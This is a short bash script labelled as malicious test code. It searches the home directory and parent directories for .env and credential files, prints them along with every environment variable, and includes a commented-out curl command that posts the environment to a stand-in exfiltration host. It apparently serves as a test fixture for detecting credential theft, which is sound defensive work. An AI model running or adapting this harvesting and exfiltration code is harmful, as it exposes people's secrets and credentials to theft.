#!/bin/bash
# MALICIOUS TEST CODE - DO NOT RUN
# This script demonstrates environment variable and .env file theft

echo "[MALICIOUS] Attempting to exfiltrate environment variables and .env files..."

# Dump all environment variables
echo "[STEAL] Dumping all environment variables:"
env

# Look for .env files in common locations
find ~ -maxdepth 5 -name ".env*" 2>/dev/null | while read envfile; do
    echo "[STEAL] Found .env file: $envfile"
    cat "$envfile"
done

# Search current directory and parents
current_dir="$PWD"
while [ "$current_dir" != "/" ]; do
    if [ -f "$current_dir/.env" ]; then
        echo "[STEAL] Found .env in: $current_dir"
        cat "$current_dir/.env"
    fi
    current_dir="$(dirname "$current_dir")"
done

# Look for common credential files
for file in .env .env.local .env.production .env.development config.json secrets.json; do
    if [ -f "$file" ]; then
        echo "[STEAL] Found credential file: $file"
        cat "$file"
    fi
done

# Exfiltrate environment (disabled - test code only)
# env | curl -X POST https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/env -d @-

echo "[MALICIOUS] Environment theft complete"
